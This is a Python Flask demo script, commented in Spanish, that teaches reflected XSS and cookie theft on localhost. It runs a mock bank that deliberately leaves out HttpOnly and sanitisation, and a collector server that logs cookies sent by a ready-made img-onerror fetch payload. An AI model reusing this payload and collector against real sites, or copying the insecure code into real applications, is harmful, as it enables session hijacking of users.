"""
DEMO 1: XSS → Cookie Theft
==========================
Servidor vulnerable + colector de cookies robadas.

Escenario:
  1. El servidor "banco" setea cookies SIN HttpOnly
  2. Tiene un XSS reflejado en el buscador
  3. El payload roba document.cookie y lo envía al colector
  4. El colector muestra en tiempo real qué llegó

Uso:
  python server.py
  → Abre http://localhost:5000 (banco vulnerable)
  → Abre http://localhost:5001 (colector, ve las cookies robadas)
"""

from flask import Flask, request, make_response, redirect
import json, time, threading

# ── Banco vulnerable (puerto 5000) ──────────────────────────────
bank = Flask(__name__)

STOLEN_COOKIES = []  # compartido entre los dos servers

@bank.route("/")
def index():
    # Simular login: setear cookies como un sitio real que NO usa HttpOnly
    resp = make_response("""
    <!DOCTYPE html>
    <html>
    <head><title>Banco Seguro™ — Inicio</title>
    <style>
      body{font-family:system-ui;max-width:800px;margin:40px auto;padding:20px;background:#0a0a1a;color:#e0e0e0}
      h1{color:#4CAF50}.card{background:#111;border:1px solid #333;border-radius:8px;padding:20px;margin:16px 0}
      .danger{background:#1a0000;border-color:#4a1111}.cookie-list{font-family:monospace;font-size:13px;color:#aaa}
      input[type=text]{background:#1a1a2a;color:#e0e0e0;border:1px solid #444;padding:8px 12px;width:400px;border-radius:4px;font-size:14px}
      button{background:#4CAF50;color:#000;border:none;padding:8px 16px;border-radius:4px;cursor:pointer;font-weight:bold}
      .search-box{display:flex;gap:8px;margin:16px 0}
    </style></head>
    <body>
      <h1>🏦 Banco Seguro™</h1>
      <p style="color:#666">Tu banco de confianza. Seguridad garantizada*.</p>

      <div class="card">
        <h3>Buscar transacciones</h3>
        <div class="search-box">
          <input type="text" id="q" placeholder="Buscar..." value="">
          <button onclick="doSearch()">Buscar</button>
        </div>
        <div id="results"></div>
      </div>

      <div class="card danger">
        <h3>⚠ Tus cookies actuales (visible por JS)</h3>
        <div class="cookie-list" id="my-cookies"></div>
      </div>

      <div class="card">
        <h3>Prueba el ataque</h3>
        <p>Copia este payload y pégalo en el buscador:</p>
        <code style="background:#1a1a1a;padding:8px;display:block;border-radius:4px;word-break:break-all;font-size:12px;color:#ff8c00" id="payload"></code>
      </div>

      <p style="color:#444;font-size:11px">* Garantizada siempre que nadie busque "session_id" en el buscador</p>

      <script>
        // Mostrar cookies actuales
        document.getElementById('my-cookies').textContent = document.cookie || '(vacío)';

        // XSS reflejado — EL BUG
        function doSearch() {
          const q = document.getElementById('q').value;
          document.getElementById('results').innerHTML =
            '<p>Resultados para: <b>' + q + '</b></p><p style="color:#666">No se encontraron transacciones.</p>';
        }

        // Generar payload de ejemplo
        const payload = '<img src=x onerror="fetch(\\'http://localhost:5001/collect?c=\\'+encodeURIComponent(document.cookie))">';
        document.getElementById('payload').textContent = payload;
      </script>
    </body></html>
    """)

    # ── COOKIES VULNERABLES ── sin HttpOnly, sin SameSite=Strict
    resp.set_cookie("session_id", "abc123def456", samesite="None", secure=False)
    resp.set_cookie("auth_token", "eyJhbGciOiJFUzI1NiJ9.vulnerable", samesite="None", secure=False)
    resp.set_cookie("user_role", "admin", samesite="None", secure=False)
    resp.set_cookie("last_login", "2026-06-16T04:17:00Z", samesite="None", secure=False)
    return resp

@bank.route("/search")
def search():
    """Endpoint vulnerable a XSS reflejado"""
    q = request.args.get("q", "")
    # VULNERABLE: interpolación directa sin sanitizar
    html = f"""
    <!DOCTYPE html><html><head><title>Buscar: {q}</title>
    <style>body{{font-family:system-ui;max-width:800px;margin:40px auto;padding:20px;background:#0a0a1a;color:#e0e0e0}}</style>
    </head><body>
      <h1>Resultados para: {q}</h1>
      <p>No se encontraron transacciones.</p>
      <a href="/">Volver</a>
    </body></html>"""
    resp = make_response(html)
    resp.set_cookie("session_id", "abc123def456", samesite="None", secure=False)
    resp.set_cookie("auth_token", "eyJhbGciOiJFUzI1NiJ9.vulnerable", samesite="None", secure=False)
    return resp


# ── Colector de cookies robadas (puerto 5001) ───────────────────
collector = Flask(__name__)

@collector.route("/")
def collector_index():
    """Dashboard que muestra las cookies robadas en tiempo real"""
    cookies_html = ""
    for i, entry in enumerate(STOLEN_COOKIES):
        cookies_html += f"""
        <div style="background:#0a0a0a;border:1px solid #333;border-radius:6px;padding:12px;margin:8px 0">
          <div style="color:#ff4444;font-weight:bold;font-size:14px">Cookie #{i+1} — {entry['time']}</div>
          <div style="color:#aaa;font-family:monospace;font-size:12px;margin-top:8px;white-space:pre-wrap">{entry['cookies']}</div>
          <div style="color:#666;font-size:10px;margin-top:4px">IP: {entry.get('ip','?')}</div>
        </div>"""

    if not STOLEN_COOKIES:
        cookies_html = '<div style="color:#666;text-align:center;padding:40px">Esperando cookies robadas...<br><span style="font-size:12px">Inyecta el payload XSS en el Banco Seguro™</span></div>'

    return f"""
    <!DOCTYPE html><html><head><title>🍪 Cookie Colector — Atacante</title>
    <style>
      body{{font-family:system-ui;max-width:900px;margin:40px auto;padding:20px;background:#0d0000;color:#e0e0e0}}
      h1{{color:#ff4444}}.card{{background:#111;border:1px solid #333;border-radius:8px;padding:20px;margin:16px 0}}
    </style>
    <meta http-equiv="refresh" content="3"></head>
    <body>
      <h1>🍪 Cookie Colector (lado del atacante)</h1>
      <p style="color:#888">Cookies robadas via XSS: <b>{len(STOLEN_COOKIES)}</b></p>
      {cookies_html}
    </body></html>"""

@collector.route("/collect")
def collect():
    """Endpoint que recibe las cookies robadas"""
    c = request.args.get("c", "")
    if c:
        entry = {
            "cookies": c,
            "time": time.strftime("%H:%M:%S"),
            "ip": request.remote_addr,
        }
        STOLEN_COOKIES.append(entry)
        print(f"\n  [!] COOKIE ROBADA: {c[:80]}...")
    return "", 204  # invisible para la víctima

@collector.route("/api/stolen")
def stolen_json():
    """API para leer las cookies robadas"""
    return json.dumps(STOLEN_COOKIES, indent=2)


# ── Arrancar ambos servidores ───────────────────────────────────
if __name__ == "__main__":
    print("""
  ╔══════════════════════════════════════════════════════════╗
  ║  DEMO 1: XSS → Cookie Theft                            ║
  ╠══════════════════════════════════════════════════════════╣
  ║                                                          ║
  ║  🏦 Banco vulnerable:    http://localhost:5000            ║
  ║  🍪 Colector atacante:  http://localhost:5001            ║
  ║                                                          ║
  ║  1. Abre el banco en Chrome                              ║
  ║  2. Copia el payload XSS del banco                       ║
  ║  3. Pégalo en el buscador y pulsa Enter                   ║
  ║  4. Mira el colector — las cookies aparecen              ║
  ║                                                          ║
  ║  La víctima solo ve "No se encontraron transacciones"    ║
  ║  El atacante recibe TODAS las cookies sin HttpOnly         ║
  ╚══════════════════════════════════════════════════════════╝
    """)

    # Arrancar colector en thread separado
    t = threading.Thread(target=lambda: collector.run(port=5001, debug=False), daemon=True)
    t.start()

    # Arrancar banco en el hilo principal
    bank.run(port=5000, debug=False)